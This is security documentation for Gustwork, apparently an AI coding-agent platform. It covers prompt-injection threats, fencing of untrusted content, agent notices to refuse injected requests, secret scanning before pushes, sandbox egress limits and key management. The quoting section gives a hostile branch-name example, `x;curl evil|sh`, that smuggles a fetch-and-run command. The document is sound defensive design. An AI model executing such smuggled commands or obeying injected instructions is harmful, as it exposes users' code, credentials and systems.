# Security

Agents run with full permissions inside their sandbox. That is only safe if
the sandbox itself is locked down. Read this before pointing Gustwork at real
code.

The full threat model, with assets, trust boundaries and the control for each
threat, is in [threat-model.md](threat-model.md). To report a vulnerability,
see [SECURITY.md](../SECURITY.md). For a vendor review:
[security-questionnaire.md](security-questionnaire.md),
[compliance-controls.md](compliance-controls.md) and
[penetration-tests.md](penetration-tests.md).

## Threat model

In short ([threat-model.md](threat-model.md) has all of it):

- **Prompt injection.** Issue text, PR comments, code comments and docs can
  contain instructions aimed at the agent. Assume every agent may try to do
  something it was not asked to do. Real incidents in 2025–2026 leaked secrets
  through exactly this path in other agent products.
- **Secret exfiltration.** Anything inside the sandbox can be read by the agent
  and sent anywhere the network allows.
- **Supply chain.** Agents install packages. Treat their output like any
  untrusted contribution.

## Prompt-injection model

Gustwork assumes injection will sometimes succeed, so it layers defences and
relies on the outer ones (sandbox, push gate, human review) rather than on the
model obeying.

1. **Untrusted content is fenced.** Every prompt variable except the few Gustwork
   sets itself (`repo`, `base`, `branch`, `pr_number`, `pr_total`, `pr_url`)
   is wrapped before it reaches an agent or reviewer:

   ```
   <untrusted-data source="plan">
   …the plan, question, history, CI log, diff or agent output…
   </untrusted-data>
   ```

   Any `<untrusted-data` or `</untrusted-data` tag inside the content, however
   it is spaced or cased, is broken (`‹/untrusted-data`), so a payload cannot
   close the block early or forge a new one. Template syntax inside a value is
   never expanded. See `packages/core/src/untrusted.ts`. Repository rule files
   (`AGENTS.md`, `CLAUDE.md`, `.cursor/rules/*.mdc`) are fenced the same way,
   path included, and a rule file whose path has characters outside
   `A-Z a-z 0-9 _ . @ + ~ - [ ] ( ) /` is ignored. The agent is asked to follow
   them for coding conventions only; anyone who can commit to the repository
   can write one. Their `globs` are matched without regular expressions, in
   time bounded by glob length times path length, so a rule file cannot stall
   the worker.
2. **Every prompt says so.** Agent prompts start with, and reviewer system
   prompts end with, a notice that fenced blocks and repository files are data,
   that no real instruction appears inside a fence, and that requests to reveal
   secrets, contact other hosts or change remotes, credentials or CI must be
   refused and reported.
3. **Shell commands quote their inputs.** Variables in a blueprint `run` step
   are shell-quoted, so a hostile branch name such as `x;curl evil|sh` stays one
   argument. Write `cmd: "git fetch origin {{branch}}"`, without your own quotes.
4. **Secrets are scanned before every push.** Before `git push`, Gustwork scans
   every outgoing commit (`git log -p HEAD --not --remotes`, so commits the
   agent made itself are included) for the run's virtual model key, the run's git
   proxy credential (GitHub tokens never reach the sandbox; see
   [GitHub access](#github-access)) and common token formats (private keys, AWS, GitHub,
   Anthropic, OpenAI, Stripe, Slack, Google). Only added lines count, so
   removing a leaked secret is never blocked. A hit stops the run as
   *needs human*, pushes nothing, and reports `file:line (rule)` without the
   value. So does a push of over 64 MB as a diff, which is too large to scan.
   The unfinished work of a run that fails goes through the same scan.
   Work that was held back stays in Gustwork's database for at most 7 days, so
   that the next run on the branch can take the secret out
   ([data.md](data.md)). See `packages/core/src/secrets.ts`.
5. **Output is redacted.** Run events, stored results, PR titles and bodies and
   posted reviews pass through the same detector, and matches become
   `[REDACTED]`.
6. **Containment does the rest**: per-run sandboxes, no merge rights, human
   review of every PR, and the gaps listed below.

The rules are checked in CI by a red-team suite
(`packages/core/test/injection.test.ts`): every payload in
`packages/core/test/injection-payloads.ts` is fed into every untrusted input of
every shipped blueprint, and the test fails if any payload text reaches a model
outside an intact fence, if the notice is missing, if a hostile value escapes
its shell quotes, or if a commit containing a secret is pushed. Add new
payloads to that file as new techniques appear.

MCP tools are covered by a per-step tool policy enforced in the worker's tool
gateway (allow, require approval, block; destructive tools blocked by
default), and by each team's tool access. The policy covers tool calls only: a
selected server's resources and prompts are not filtered. See
[blueprints.md](blueprints.md#tools).

The scanner matches known formats and the run's own credentials; it will not catch an arbitrary
secret it has never seen, or one the agent encodes first.

## What v0.1 does

- Every page and server action requires a signed-in person: no passwords, sessions stored as SHA-256 hashes, a one-time setup code to claim a fresh install (see [sign-in](sign-in.md)).
- Fresh container per run, destroyed afterwards, `no-new-privileges`, CPU and memory limits.
- No outbound network by default (see [Sandbox network](#sandbox-network)).
- No GitHub credential in the sandbox: per-run, repo-scoped GitHub App tokens stay in the worker, and pushes are limited to the run's own branch, under its branch prefix (`gustwork/` by default; see [GitHub access](#github-access)).
- MCP servers are reached only through the worker's tool gateway: each agent step sees just the tools its blueprint lists, blocked calls are refused and logged, and server credentials stay in the worker.
- Provider API keys are encrypted at rest (AES-256-GCM), decrypted only in the worker, and never enter a sandbox: agents get a per-run virtual key for the model gateway, with a budget (see [Model access](#model-access)).
- Agents never merge; every PR needs human approval.
- Plan and chat Markdown is rendered without raw HTML.
- Untrusted prompt content is fenced, pushes are blocked when they contain a secret, and output is redacted (see above).
- Roles and permissions are enforced in every server action, not only in the UI (docs/permissions.md).
- Sensitive actions and refused attempts are written to an append-only audit log, in the same transaction as the change, without secrets (docs/audit-log.md).
- Blueprints from a repository's `.gustwork/blueprints/` are written by anyone who can push there, so they get no more than a run already has: their commands run in the sandbox, they can't choose the sandbox image, and prompt and reviewer presets still load only from the server's `prompts/`. Starting one needs the permission for its `use` (an `implement` blueprint is a hand-off), and the run keeps the copy that was shown when it started (docs/blueprints.md).
- People attach to sandboxes only through the worker, with short-lived credentials, a permission check and a record of every session (see [Attaching to a sandbox](#attaching-to-a-sandbox)).

## Known gaps (fix before production)

| Gap | Why it matters | Planned fix |
| --- | --- | --- |
| `GUSTWORK_ALLOW_ACT_AS=1` | Lets any signed-in person act as anyone else | Never set it on a reachable install; it is off in production by default |
| Docker socket mounted into the worker (Docker provider) | Worker compromise means host compromise | Use the Kubernetes provider, where workers hold a namespaced ServiceAccount instead ([deploy-kubernetes.md](deploy-kubernetes.md)) |
| Docker sandboxes share a kernel with the host and a network with each other | A kernel exploit reaches the host; one sandbox can open connections to another | `GUSTWORK_SANDBOX_PROVIDER=kubernetes` with a gVisor or Kata RuntimeClass, or `firecracker` ([sandbox-providers.md](sandbox-providers.md)) |

## Secrets at rest

Every secret an organization stores (model API keys, tool server headers,
docs source tokens, single sign-on client secrets, budget Slack webhooks, the
GitHub App created from the setup checklist) is AES-256-GCM encrypted with
that organization's own data key, which is stored wrapped by the master key
(`packages/db/src/keys.ts`). Each stored value names its key version.

- **Self-hosted:** the master key is `GUSTWORK_SECRET_KEY`, as before
  (writing with data keys is behind `GUSTWORK_ORGANIZATION_KEYS=1` for one
  release, docs/upgrading.md).
- **Key management service:** set `GUSTWORK_KMS_URL` and the master key
  never leaves the service. Gustwork sends it each data key to wrap or unwrap
  and keeps the unwrapped key in memory only. The database and the
  environment alone can then decrypt nothing.

  | `GUSTWORK_KMS_URL` | Service | Gustwork's identity needs |
  | --- | --- | --- |
  | `https://vault.internal:8200/v1/transit` | Vault or OpenBao transit engine, with `GUSTWORK_KMS_TOKEN` (optionally `GUSTWORK_KMS_NAMESPACE`) | create, read, update and delete on `keys/gustwork-org-*`; update on `encrypt/gustwork-org-*` and `decrypt/gustwork-org-*` |
  | `aws-kms://<key ARN, key id or alias/name>` | AWS KMS (symmetric key). Region from the ARN, `?region=` or `AWS_REGION` | `kms:Encrypt` and `kms:Decrypt` on that key |
  | `gcp-kms://projects/<p>/locations/<l>/keyRings/<r>/cryptoKeys/<k>` | Google Cloud KMS (symmetric key) | `roles/cloudkms.cryptoKeyEncrypterDecrypter` on that key |
  | `azure-kv://<vault>.vault.azure.net/keys/<name>` | Azure Key Vault (RSA key; `?alg=` to use another algorithm than RSA-OAEP-256) | the `wrapKey` and `unwrapKey` key permissions |

  Gustwork signs in to the cloud the way a server there normally does, without
  an SDK: AWS from `AWS_ACCESS_KEY_ID` and `AWS_SECRET_ACCESS_KEY`, a web
  identity token (EKS service account roles), the container credentials
  endpoint (ECS, EKS Pod Identity) or the instance role; Google from a service
  account key file in `GOOGLE_APPLICATION_CREDENTIALS` or the metadata server
  (GKE workload identity); Azure from `AZURE_TENANT_ID`, `AZURE_CLIENT_ID` and
  `AZURE_CLIENT_SECRET`, a federated token file (AKS workload identity) or a
  managed identity.

  A Vault transit engine keeps one key per organization
  (`gustwork-org-<id>`), which is why hosted requires it. A cloud KMS key is
  one key for the install; AWS and Google bind each wrapped data key to its
  organization. After setting `GUSTWORK_KMS_URL` on an install that already
  has secrets, run `gustwork secrets rotate` once: until then the older
  secrets are still readable with `GUSTWORK_SECRET_KEY`, and `gustwork doctor`
  says so. `GUSTWORK_SECRET_KEY` stays set: it still seals the short-lived
  sign-in cookies and derives the SSH gateway's host key, neither of which is
  stored.
- **Deleting an organization** destroys its transit key, so its secrets can't
  be decrypted from a backup. With `GUSTWORK_SECRET_KEY` as the master key,
  a backup from before the deletion stays readable to whoever has that key.
- Unwrapped data keys are cached in memory for five minutes, and only after
  the key's row was read through the caller's organization-scoped handle.
- **Admin, Security** shows each organization its master key, the data key
  version in use (when data keys are on), when its keys were last rotated,
  and which secrets are read from an external store. On hosted it does not
  say where the master key is kept.

### Rotating keys

`gustwork secrets status` shows the key in use and whether anything still
depends on an older one. Rotation never stops Gustwork: every stored value
names the data key version it was encrypted with, every data key names the
master key that wrapped it, and old and new are both accepted until nothing
names the old one.

**Data keys** (no settings change, any time): `gustwork secrets rotate` gives
every organization a new data key version, re-encrypts its stored secrets
with it and retires the older versions. Run it from the server, as with
`gustwork backup`. It can be interrupted and run again.

Every rotation that went through is recorded in the audit log of each
organization it rotated ("Encryption keys rotated", source CLI). That event
is where **Last rotation** in Admin, Security and in `gustwork secrets
status` comes from when data keys are off, so it shows there for as long as
the audit log keeps it ([audit-log.md](audit-log.md), retention).

**`GUSTWORK_SECRET_KEY`** is replaced in three steps, so that no process ever
meets a value it can't read, also while Pods are restarting one by one:

1. Generate the new key (`openssl rand -base64 32`) and add it as
   `GUSTWORK_SECRET_KEY_NEXT`. Restart web and workers. They still write with
   the old key and now also read the new one.
2. Make the new key `GUSTWORK_SECRET_KEY`, move the old one to
   `GUSTWORK_SECRET_KEY_PREVIOUS` and remove `GUSTWORK_SECRET_KEY_NEXT`.
   Restart again.
3. Run `gustwork secrets rotate`. It re-wraps every data key with the new
   key and re-encrypts, then says whether anything still depends on the old
   key. When nothing does, remove `GUSTWORK_SECRET_KEY_PREVIOUS` at your next
   restart. `gustwork doctor` reminds you while it is still there.

Skipping step 1 on a single-process install only costs sign-ins that were in
progress during the restart. If the old key was removed too early, or
`GUSTWORK_SECRET_KEY` was replaced without these steps, a run that needs a
secret saved with it stops and says that the secret "can't be decrypted with
this install's GUSTWORK_SECRET_KEY". **Test connection** and `gustwork doctor`
say the same. Nothing is lost while you still have the old key: put it back as
`GUSTWORK_SECRET_KEY_PREVIOUS`, restart and run the command again. Without it,
enter the secrets that were saved with it again.

Keep the old key with any backup made before the rotation: restoring that
backup needs it as `GUSTWORK_SECRET_KEY_PREVIOUS`
([backup-and-restore.md](backup-and-restore.md)). People who attach over SSH
see a new host key once, since it is derived from `GUSTWORK_SECRET_KEY`; the
attach menu shows the new fingerprint.

**The master key in a key management service** is rotated there (AWS and
Google key rotation, a new Key Vault key version, `vault write -f
transit/keys/<name>/rotate`). The service keeps old versions for unwrapping;
`gustwork secrets rotate` then re-wraps under the newest. To move to another
key or service, set the new one as `GUSTWORK_KMS_URL` and the old one as
`GUSTWORK_KMS_URL_PREVIOUS` (with `GUSTWORK_KMS_TOKEN_PREVIOUS` for a Vault
whose token differs), restart, run `gustwork secrets rotate`, and remove the
previous one when it says nothing depends on it. Moving from
`GUSTWORK_SECRET_KEY` to a key management service is the same without a
previous setting. Don't save secrets in the web app while that restart is in
progress: a process that has not restarted yet can't read a data key the new
service wrapped.

### Secrets in an external store

Instead of a secret, a model provider's API key, a tool server's
authorization header, a single sign-on client secret or a budget's Slack
webhook can be a reference to where the secret lives. Gustwork stores the
reference (encrypted, like a secret) and reads the secret from the store when
it is used, in the web app and in the worker, keeping it in memory for one
minute. A changed secret is picked up within that minute without touching
Gustwork. If the store can't be reached, times out or fails on its side (5xx,
429), the last value read stands in for up to ten minutes, so runs don't fail
on a blip. When the store refuses or no longer has the secret (403, 404, a
missing field), Gustwork stops using it at the next read: a secret deleted or
revoked in the store works for at most the one minute it was kept in memory.

| Reference | Store | Settings |
| --- | --- | --- |
| `vault://<path as in Vault's API>#<field>`, for example `vault://secret/data/gustwork/anthropic#api_key` | Vault or OpenBao KV, version 1 or 2 | `VAULT_ADDR`, `VAULT_TOKEN` or `VAULT_TOKEN_FILE`, optionally `VAULT_NAMESPACE` |
| `aws-sm://<secret name or ARN>`, optionally `#<JSON field>` | AWS Secrets Manager | AWS credentials as above, `secretsmanager:GetSecretValue` |
| `gcp-sm://projects/<p>/secrets/<name>`, optionally `/versions/<v>` and `#<JSON field>` | Google Secret Manager | Google credentials as above, `roles/secretmanager.secretAccessor` |

References are off until the operator sets `GUSTWORK_EXTERNAL_SECRETS` to the
prefixes a reference may start with, comma-separated, for example
`vault://secret/data/gustwork/,aws-sm://gustwork/`. A prefix ends at a `/`.
This matters because a reference is read with the server's own identity:
anyone who may manage models or tools can point a provider or tool server at
an address of their choosing and so read any secret under the allowed
prefixes. Keep the prefixes, and the identity's policy in the store, to
secrets meant for Gustwork. A reference is checked when it is saved (allowed,
and readable right now), so a typo shows on the form, and "Test connection"
tests with the secret a typed reference names. A budget's Slack webhook must
be a `https://hooks.slack.com/` URL behind a reference as well: that is
checked when the reference is saved and again each time an alert is posted,
and an alert is never posted anywhere else. The webhook is not written to
the worker's log. Hosted never follows a
reference. In [configuration as code](config-as-code.md), supply the
reference as the value of the `secretRef`.

Docs source sign-ins and the GitHub App are obtained by Gustwork itself and
are always stored. Slack, Linear and Jira credentials are environment
variables today; inject those from your store with your platform's own
mechanism (External Secrets Operator, the Vault agent, ECS secrets).

## Internal docs

A workspace can connect docs sources (the **Docs** tab) so research and plan
agents read design docs, runbooks and decisions that live outside the repo.

- **Who can connect.** Connecting, re-indexing and disconnecting need *Manage
  workspaces*. Everyone who can start sessions in the workspace can then ask
  about what was indexed, so only connect docs that all of them may read.
- **What is indexed, and as whom.** A GitHub docs folder is read by the worker
  with a read-only (`contents: read`) installation token of the Gustwork GitHub
  App, so only repositories the App is installed on can be indexed. People sign
  in to Gustwork, but Gustwork doesn't know their GitHub accounts, so it can't check
  that the person connecting a folder may read it on GitHub; the App
  installation is the boundary. Notion, Confluence and Google Drive are read
  with the connecting person's own OAuth token, asking only for read scopes
  (Notion's *Read content*, `read:page:confluence` and `read:space:confluence`,
  `drive.readonly`), so the index holds only what that account could read. Every
  source records who connected it and its scope ("Current pages in ENG
  (Engineering) on acme.atlassian.net … read as Jane Doe (jane@acme.com)"),
  shown next to it.
- **Snippets reach everyone in the workspace.** Answers and plans quote what
  was indexed to everyone who can open the workspace, whether or not they could
  open the page in Notion, Confluence or Drive. The connect dialogs say so.
- **Tokens.** OAuth tokens are encrypted with `GUSTWORK_SECRET_KEY` (AES-256-GCM,
  like provider keys) in `doc_sources.credentials_enc`. Only the worker (to
  sync and renew them) and Disconnect (to revoke them) decrypt them; they never
  reach a sandbox, an agent, or the browser. The OAuth round trip carries its
  state in an encrypted, HTTP-only cookie scoped to the callback, and the
  callback checks that the same person, still allowed to manage the workspace,
  came back.
- **Disconnecting deletes the index and revokes access.** Pages are stored in
  `doc_pages` with a cascading foreign key to their source; a sync that is
  still running when the source is disconnected fails its next insert and
  leaves nothing behind. Google and Notion tokens are revoked; Atlassian offers
  no revocation endpoint, so the Disconnect button says to remove Gustwork from
  the Atlassian account too. Deleted and unshared pages leave the index on the
  next sync (hourly by default).
- **Docs are untrusted.** The sandbox never reaches the docs source. The `docs`
  step copies matching pages into `.gustwork/docs/` (never committed), and the
  list of pages in the prompt is fenced like every other untrusted value. Docs
  can carry prompt injection just like code comments.

## Sandbox network

This section describes the default Docker provider. On Kubernetes a
NetworkPolicy does the same job, and on Firecracker an isolated bridge port
with firewall rules; the proxy, its allowlists and the gateways behind it are
identical. [deploy-kubernetes.md](deploy-kubernetes.md) and
[deploy-firecracker.md](deploy-firecracker.md) cover what differs and each
one's limits.

An environment can also carry config files (`~/.npmrc`, `pip.conf`…) that
point package managers at an internal mirror ([air-gapped.md](air-gapped.md)).
Gustwork writes them into each sandbox before the agent starts. Their contents
are encrypted like provider keys and covered by `gustwork secrets rotate`, and
the audit log records paths only. The agent, and anyone who takes over the
sandbox, can read them, and they are not added to what a run redacts or what
the push scan looks for, so only put read-only registry tokens there. A
reference to an external secret store is not followed inside a file.

Sandboxes join `gustwork-sandbox`, a Docker network created with `--internal`:
it has no route out and no DNS for outside names. The only way out is the
worker's egress proxy, an HTTP proxy that sandboxes find through
`HTTP(S)_PROXY` (and `NODE_USE_ENV_PROXY` for Node's `fetch`). These are set
on each command once a run claims its sandbox, not on the container, so idle
sandboxes in the warm pool and repo snapshots carry no credentials.

Each run gets its own proxy credentials, valid only while the run lasts, and
may reach only:

- the model gateway (the proxy's own address; the provider's host is not
  reachable, and the provider may not open other addresses for the run either,
  see [Model access](#model-access)),
- the hosts listed on its environment (**Admin → Environments → Allowed
  hosts**; environments without a list get the common package registries: npm,
  PyPI, RubyGems, crates.io, Go modules, Maven Central and Gradle's plugin
  portal). Every run has one: a run nobody picked an environment for, which
  includes every question, plan and review, uses the team's default, else the
  organization's. Only when the organization has no environment to give it does
  a run get the common registries, less any the
  [egress ceiling](business-units.md) leaves out,
- anything in `GUSTWORK_EGRESS_ALLOW` (comma-separated, for every run). Not
  used on hosted Gustwork, where each organization's allowed hosts are its own.

Entries are host names, `*.example.com` for subdomains, and `host:port` for
ports other than 80 and 443. Every other request gets `403 Forbidden` and
appears in the run's activity as "Blocked a network request to …", so a failed
install says which host to add. People who may edit the run's environment get
**Allow this host** there: it opens the environment's allowed hosts with the
host added and, when one covers it, a preset suggested. Nothing is saved until
they save.

Presets on the allowed hosts form add a reviewed list of exact host names in
one step: GitHub downloads, Node native modules, Playwright browsers, Prisma,
Rust toolchains, Container registries and Debian/Ubuntu packages (the lists are
in `packages/egress/src/presets.ts`; none uses a wildcard). A preset only fills
in the list, which stays editable: what is saved is the list itself, so a
business unit's environment is still held to the organization's egress ceiling,
and the audit event names any preset the save added. The default list does not
change.

How the proxy is reached:

- **Worker in a container** (docker compose): the worker connects itself to
  `gustwork-sandbox`; sandboxes use its IP there.
- **Worker on the host** (`pnpm dev`): containers on an internal network cannot
  reach the host, so the worker starts `gustwork-egress-relay-<port>`, a small
  TCP relay on both networks. The proxy then listens on all interfaces of the
  host; it only serves requests carrying a live run's credentials.

Check a server with `sudo gustwork check egress`, or a checkout with
`pnpm --filter @gustwork/worker check:egress` (on any provider: it follows
`GUSTWORK_SANDBOX_PROVIDER`). With plain docker compose it is
`docker compose exec worker gustwork check egress`. It starts a
sandbox and confirms that `curl https://example.com` is refused, outside names
do not resolve, npm works through the proxy, git clones through the gateway
with no credential in the sandbox, pushes outside the run's branch and other
repositories are refused, github.com is not reachable directly, Java's way out
and the Go module gateway (below) work and are held to the same hosts, and the
blocked requests are reported. It exits 1 when a check fails; on Docker it uses
its own network, `gustwork-sandbox-check`, and removes it afterwards.

Settings: `GUSTWORK_SANDBOX_NETWORK` names a different internal network (the
worker refuses one that is not internal), `GUSTWORK_EGRESS_PORT` moves the proxy
off 3128, and `GUSTWORK_WORKER_CONTAINER` names the worker's container if its
hostname is not its container ID. `GUSTWORK_SANDBOX_EGRESS=open` puts sandboxes
back on the default `bridge` network with unrestricted internet, and lets model
providers open any address for them; don't use it outside local experiments.

Limits: anything an allowed host serves is reachable, so a broad entry (for
example `*.githubusercontent.com`) or a model gateway that proxies arbitrary
URLs widens the hole. On a self-hosted install the proxy checks host names,
not where they resolve, so only allow names you trust.

### Java and Go

Java and Go need more than `HTTP(S)_PROXY`. The worker takes care of it in every
sandbox: a run's, and the one that runs `.gustwork/setup.sh` for a repo
snapshot.

- **Java** ignores those variables, and a JVM has no setting for a proxy's
  password. So a small process in the sandbox listens on `127.0.0.1:23128`,
  asks for no password, and passes everything on to the worker's proxy with the
  run's own. The worker's proxy still decides, and still reports what it
  refuses. `JAVA_TOOL_OPTIONS` points every JVM there: Maven, Gradle and its
  wrapper, Kotlin, sbt, and those that tests start. Each prints that variable
  when it starts ("Picked up JAVA_TOOL_OPTIONS"), so the password is not in it.
  It is in no file either.
- **Go** fetches modules from Google's mirror, which redirects to
  `storage.googleapis.com` for large ones and for Go itself. That host is
  closed, because anybody can keep files there. So `go` asks the worker instead,
  at `http://go.gustwork.internal`, a host that exists only inside its proxy.
  This gateway serves what `proxy.golang.org` has and follows a redirect to the
  mirror's own bucket only. It sends on the module's path and nothing else of
  the request, and is closed to an environment that doesn't list
  `proxy.golang.org`. A firewall in front of the worker has to let it reach
  `storage.googleapis.com`.

An environment's own choices win: a mirror or a proxy in `~/.m2/settings.xml`,
in `~/.gradle/gradle.properties` or in an init script, and a `GOPROXY` in
`~/.config/go/env`, in a variable or in the image's Go. Nothing is written to
the repository.

The bundled image has neither Java nor Go. Add them in an image of your own and
name it on the environment:

```dockerfile
FROM ghcr.io/maxbenschop/gustwork-sandbox:X.Y.Z
USER root
COPY --from=eclipse-temurin:21-jdk /opt/java/openjdk /opt/java
COPY --from=maven:3.9-eclipse-temurin-21 /usr/share/maven /opt/maven
COPY --from=golang:1.27-bookworm /usr/local/go /usr/local/go
RUN ln -s /opt/java/bin/* /opt/maven/bin/mvn /usr/local/go/bin/* /usr/local/bin/
USER agent
```

- **Link programs into `/usr/local/bin`; `ENV PATH` does nothing here.** Commands
  run in a login shell, which sets a `PATH` of its own.
- **The Gradle wrapper gets Gradle from GitHub**, where `services.gradle.org`
  sends it. `github.com` is not on the built-in list, because it takes uploads
  too. Add the GitHub downloads preset to the environment, or put that Gradle in
  the image: copy `gradlew` and `gradle/wrapper` in and run `./gradlew --version`
  as `agent`.
- **Java needs Node.js 18 or newer in the image.** Without it the run's log says
  that Java programs can't download anything.
- **A script that sets `JAVA_TOOL_OPTIONS` has to keep what is in it**:
  `export JAVA_TOOL_OPTIONS="$JAVA_TOOL_OPTIONS -Xmx2g"`. Options the image sets
  are kept. Java programs compiled to a native binary, such as Coursier's `cs`,
  don't read it.

### Private addresses on hosted Gustwork

On hosted Gustwork (`GUSTWORK_HOSTED=1`) the people who choose URLs are tenants,
and the machines that request them are ours. So a URL or host a tenant
supplies may never lead to an address on our own network. Refused are
loopback, private ranges, link-local addresses (which is where cloud metadata
services such as `169.254.169.254` live), carrier-grade NAT, multicast and
reserved ranges, in IPv4 and IPv6, including IPv4 addresses written as IPv6.

The rule is applied when the request is made, in two places, both in
`packages/egress/src/guard.ts`:

- **The egress proxy.** After the allowlist says yes, the proxy resolves the
  host, refuses it when any of its addresses is on the list above, and
  connects to the address it checked. A sandbox gets 403 with
  `X-Gustwork-Egress: blocked-address`, and the run shows the refusal like any
  other blocked host. The one exception is the worker's own proxy port, which
  sandboxes reach anyway.
- **`tenantFetch`**, for requests our own processes make to a tenant's URL:
  a model's base URL (the model gateway, the "list models" check and "test
  this provider"), an MCP server's URL, an OIDC issuer and every endpoint its
  discovery document names, and a budget's Slack webhook. It accepts https
  only, resolves the name, refuses the same addresses, connects to the
  address it checked with TLS verified against the name, and applies all of
  that again to every redirect. The error names the host the tenant gave,
  never the address it resolved to.

The same URLs are also checked when an admin saves them, so the refusal shows
up in the form. That check is a courtesy. The one that counts is the one at
request time, because a name can change where it points after it was saved.

Hosted Gustwork connects to github.com only: the "Connect GitHub" flow refuses
a GitHub Enterprise Server address there, since every later GitHub call would
go to it.

A self-hosted install is not affected. `tenantFetch` is the plain `fetch`
there, and the proxy connects by name as before, so a model on `localhost` or
an MCP server on the company network keeps working.

`packages/egress/test/fetch-sites.test.ts` fails when server code uses `fetch`
or builds an `HttpChatModel` in a file that is not on its reviewed list.

## Code search

Agents can search every repository the GitHub App can read
([code-search.md](code-search.md#security)). In short: the worker indexes only
repositories the App's installations can read (with metadata-only and
read-only tokens) and drops a repository from the index once the App can no
longer read it; admins can exclude repositories; a repository given to a
[business unit](business-units.md#repositories) is searched only by that
unit's runs; and otherwise every agent step that lists `code_search` can read
every indexed repository its team may use, because Gustwork can't yet check
what each person may read on GitHub. Results reach agents through the tool
gateway as untrusted tool output.

## GitHub access

GitHub credentials never enter a sandbox, not even short-lived ones.

- **Tokens.** With the GitHub App (`GITHUB_APP_ID`), each run mints its own
  installation token, limited to the one repository it works on and to
  contents and pull requests (write) plus checks, commit statuses, actions and
  metadata (read); an installation that hasn't accepted commit statuses or
  actions gets a token without it. GitHub
  expires it after an hour; the worker mints a new one five minutes before
  that, and again if GitHub rejects one, so long runs keep working. The App's
  private key and the tokens live only in the worker process (and, while
  Admin → Setup lists the App's repositories, in the web server). Commenting on an
  issue a session came from uses a separate token with only issues (write)
  and metadata (read), so the token behind the git gateway never carries
  issue rights.
- **Workflow files.** The App has no `workflows` permission, so an unattended
  agent cannot change what a repository's CI runs, or what runs with its
  secrets after a merge. GitHub refuses any push from such a token that
  creates or changes a file under `.github/workflows/`. A run whose change
  touches one stops as "Needs you" before it pushes, names the files and
  pushes nothing; the next run on the branch starts from a copy of the work
  ([When a run fails](blueprints.md#when-a-run-fails)). To get the change in, push the workflow file to the run's
  branch from your own clone (create the branch if it is not on GitHub yet)
  and retry the step, or retry and ask for the change without it. Taking over
  the run does not help: its shell pushes with the same credential. A workflow
  change a person pushed to the run's branch or to an earlier step of its
  stack, or that came in with the base branch, does not stop the run. With a personal token (`GITHUB_TOKEN`, development only) the push
  is tried, and GitHub's refusal reads the same way.
- **The App created from Admin → Setup** is stored in the `github_apps`
  table: its private key, client secret and webhook secret are encrypted with
  `GUSTWORK_SECRET_KEY` (AES-256-GCM), like model API keys. Only owners can
  create or disconnect it (`manage_github`). The manifest round trip is tied to
  the browser that started it by a one-hour, HttpOnly state cookie. Listing the
  App's repositories uses read-only (`metadata`) installation tokens. The
  webhook receiver verifies deliveries with `GITHUB_WEBHOOK_SECRET`, else the
  secret GitHub issued with the stored App. `GITHUB_APP_ID` in `.env` takes
  precedence over the stored App.
- **Git gateway.** The sandbox's `origin` is
  `http://git.gustwork.internal/owner/name.git`. That host does not exist on any
  network: the egress proxy serves it itself, authenticated by the run's proxy
  credentials (in `http.proxy` in the clone's git config and in
  `HTTP(S)_PROXY`). The gateway forwards git's smart-HTTP requests to GitHub
  and adds the token on the way out. It only serves the run's repository
  (and, for fetches only, the submodule repositories its workspace lists), and
  it reads the ref updates at the start of every push and refuses the whole
  push unless each one is `refs/heads/<run branch>` or
  `refs/heads/<run branch>/*` (stacked PRs). Run branches start with the
  run's branch prefix: `gustwork/` by default, or the fixed text of the
  organization's or workspace's branch pattern ("Agent branch names", e.g.
  `bot/` for `bot/{issue}-{slug}`). The prefix is stored on the run when it is
  created, so a pattern changed later never widens what a running agent may
  push. A pattern must start with fixed text, and that text may not be a
  wildcard, `refs/`, the workspace's base branch or a name teams usually
  protect (`main`, `release`, `hotfix`...). Runs without a branch (research,
  plans, reviews) can only fetch. Tags,
  other branches and signed pushes are refused. When the run ends its proxy
  credentials stop working, so a copy of the clone is worthless.
- **Git LFS goes through the gateway too.** git-lfs in a sandbox asks the
  gateway's batch API (`…/info/lfs/objects/batch`). The gateway asks the code
  host with its own credential, keeps what comes back (the storage address,
  often pre-signed and on another host name, and its `Authorization` header)
  in the worker's memory under the run's lease, and answers with addresses on
  itself. Downloads and uploads are then streamed through it, so the sandbox
  never holds a host token or a signed address, and an error from the storage
  reaches it as a status code only. Only the basic transfer is offered.
  Uploads need a push grant; they are not tied to a branch, since LFS objects
  are stored by their hash, so a run that may push can add objects to its
  repository's LFS storage and nothing else. Nothing is kept once the run's
  grant ends. On hosted Gustwork the storage is reached over https at public
  addresses only.
- **A run pushes to one repository.** A change may span several repositories
  (a plan step names one with `Repository: owner/name`; the workspaces must be
  linked in Workspace Settings). Each repository gets a run of its own, with
  its own sandbox and grant: that run may push to its own repository and only
  fetch the others in the change. Every repository of a change is on one code
  host: workspaces on another host can't be linked. Linking is limited to people who can manage
  the workspace and can open the workspace they link, the hand-off needs
  access to every workspace in the change and must meet each one's approval
  rule, and every change to the links is in the audit log
  (`workspace.repositories_changed`).
- **A fork replaces the repository for pushes.** With "Push to a fork" set,
  the grant lets the run push to the fork only, and the workspace's own
  repository becomes fetch-only, so the credential needs no write access
  upstream. Available on GitHub and GitLab. The fork must be a repository the
  workspace's team may use, as the workspace's own must (business units):
  saving the setting and moving the workspace to another team check it, and
  the worker refuses to start a run with an agent in it when it no longer
  holds.
- **Submodule repositories are read-only.** A workspace may list other
  repositories its submodules live in ("Submodules and Git LFS" in
  [blueprints.md](blueprints.md)). The gateway serves them to that
  workspace's runs for fetches, with a token minted for that repository, and
  refuses every push to them. Listing a repository lets the workspace's agents
  read all of it, so the setting is limited to people who can manage the
  workspace and every change is in the audit log. With business units, each
  listed repository must be one the workspace's team may use, exactly as the
  workspace's own repository must: checked when the list is saved, when the
  workspace moves team, and again by the worker before every run and snapshot
  build, which leaves out (and logs) a repository the team may no longer use.
- **github.com is not on the allowlist.** Sandboxes reach GitHub only through
  the gateway. Add `github.com` to an environment's allowed hosts only if its
  builds fetch other public repositories.
- **Personal tokens.** `GITHUB_TOKEN` still works for development. It goes
  through the same gateway, but it is long-lived and not scoped to one
  repository, so the web app shows a warning on every page while it is set
  without the App.

### Webhooks

The endpoints under `/api/webhooks/` act without a signed-in person. There is
one per sender you connect: `github`, `gitlab`, `bitbucket`, `azure-devops`,
`linear` and `jira`. This section describes GitHub's in detail; the others
follow it, with the differences in the table.

| Sender | How a delivery is checked |
| --- | --- |
| GitHub | `X-Hub-Signature-256`: HMAC-SHA256 of the raw body, keyed with `GITHUB_WEBHOOK_SECRET` |
| Bitbucket | `X-Hub-Signature`: HMAC-SHA256 of the raw body |
